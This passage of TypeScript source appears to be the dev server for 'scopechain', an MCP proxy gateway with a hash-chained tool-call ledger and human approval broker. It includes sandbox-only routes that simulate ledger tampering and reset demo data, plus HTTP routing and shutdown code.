            'SELECT * FROM ledger_receipts ORDER BY seq DESC LIMIT 1',
          )
          .get() as LedgerReceipt | undefined;

        if (!latest) {
          sendJson(res, 409, {
            error: 'Ledger is empty — trigger at least one tool call before simulating tail truncation.',
          });
          return;
        }

        db.prepare('DELETE FROM ledger_receipts WHERE seq = ?').run(latest.seq);
        broadcastStateChange('simulate_tamper_tail');
        sendJson(res, 200, {
          scenario,
          deletedReceipt: {
            seq: latest.seq,
            tool_name: latest.tool_name,
            decision: latest.decision,
            curr_hash: latest.curr_hash,
          },
          remainingCount: ledger.listReceipts().length,
        });
        return;
      }

      if (scenario === 'reset-demo') {
        const resolvedTmp = path.resolve(os.tmpdir());
        const resolvedDb = path.resolve(dbPath);
        const isTempSandboxDb =
          resolvedDb.startsWith(`${resolvedTmp}${path.sep}`) &&
          path.basename(resolvedDb).startsWith('scopechain-dev');

        if (!isTempSandboxDb) {
          sendJson(res, 403, {
            error:
              'Sandbox reset is restricted to the temporary scopechain-dev sandbox database.',
          });
          return;
        }

        const resetCounts = db.transaction(() => {
          const receiptsRes = db.prepare('DELETE FROM ledger_receipts').run();
          const approvalsRes = db.prepare('DELETE FROM hitl_approvals').run();
          return {
            deletedReceipts: receiptsRes.changes,
            deletedApprovals: approvalsRes.changes,
          };
        })();

        broadcastStateChange('simulate_reset_demo');
        sendJson(res, 200, {
          scenario,
          ok: true,
          ...resetCounts,
        });
        return;
      }

      sendJson(res, 404, { error: `Unknown simulation scenario "${scenario}"` });
      return;
    }

    sendJson(res, 404, { error: `Unknown API route: ${method} ${pathname}` });
  };

  let boundPort = port;
  const gatewayServer = http.createServer((req, res) => {
    const method = (req.method ?? 'GET').toUpperCase();
    const url = new URL(req.url ?? '/', `http://127.0.0.1:${boundPort}`);
    const pathname = url.pathname;

    if (pathname === '/health' || pathname === '/mcp' || pathname.startsWith('/mcp/')) {
      void forwardToInternalProxy(req, res, internalProxyBaseUrl)
        .then(() => {
          if (pathname.startsWith('/mcp')) {
            broadcastStateChange('mcp_call');
          }
        })
        .catch((err: unknown) => {
          if (res.writableEnded || res.destroyed) return;
          if (err instanceof Error && err.name === 'AbortError') return;
          if (!res.headersSent) {
            sendJson(res, 502, {
              jsonrpc: '2.0',
              id: null,
              error: {
                code: -32603,
                message: `[scopechain] Gateway proxy error: ${err instanceof Error ? err.message : String(err)}`,
              },
            });
          } else {
            res.end();
          }
        });
      return;
    }

    if (pathname.startsWith('/api/')) {
      void handleApiRequest(req, res, url, boundPort).catch((err: unknown) => {
        if (res.writableEnded || res.destroyed) return;
        if (!res.headersSent) {
          sendJson(res, 500, {
            error: err instanceof Error ? err.message : String(err),
          });
        } else {
          res.end();
        }
      });
      return;
    }

    if (method === 'GET' || method === 'HEAD') {
      serveStaticUi(req, res, uiDistDir, pathname);
      return;
    }

    sendJson(res, 405, { error: `Method ${method} not allowed` });
  });

  await new Promise<void>((resolve, reject) => {
    gatewayServer.once('error', reject);
    gatewayServer.listen(port, host, () => {
      gatewayServer.off('error', reject);
      const addr = gatewayServer.address() as AddressInfo | null;
      if (addr?.port) {
        boundPort = addr.port;
      }
      resolve();
    });
  });

  const shutdown = async (): Promise<void> => {
    clearInterval(dbPollTimer);
    clearInterval(keepAliveTimer);
    for (const client of sseClients) {
      client.end();
    }
    sseClients.clear();
    await new Promise<void>((resolve) => {
      gatewayServer.close(() => resolve());
    });
    await internalProxy.stop();
    await mockUpstream.close();
    db.close();
  };

  process.once('SIGINT', () => {
    void shutdown().finally(() => process.exit(0));
  });
  process.once('SIGTERM', () => {
    void shutdown().finally(() => process.exit(0));
  });

  process.stdout.write(
    `[scopechain dev] Console UI listening on http://127.0.0.1:${boundPort}/\n`,
  );
  process.stdout.write(
    `[scopechain dev] Streamable HTTP MCP proxy listening on http://${host}:${boundPort}/mcp -> ${mockUpstream.url}\n`,
  );
  process.stdout.write(
    `[scopechain dev] Health endpoint: http://127.0.0.1:${boundPort}/health\n`,
  );
  process.stdout.write(
    `[scopechain dev] HITL broker (internal loopback): ${hitlBroker.getBaseUrl()}/approvals/:id/decision\n`,
  );
}

startDevServer().catch((err: unknown) => {
  process.stderr.write(
    `[scopechain dev] Failed to start: ${err instanceof Error ? err.message : String(err)}\n`,
  );
  process.exit(1);
});
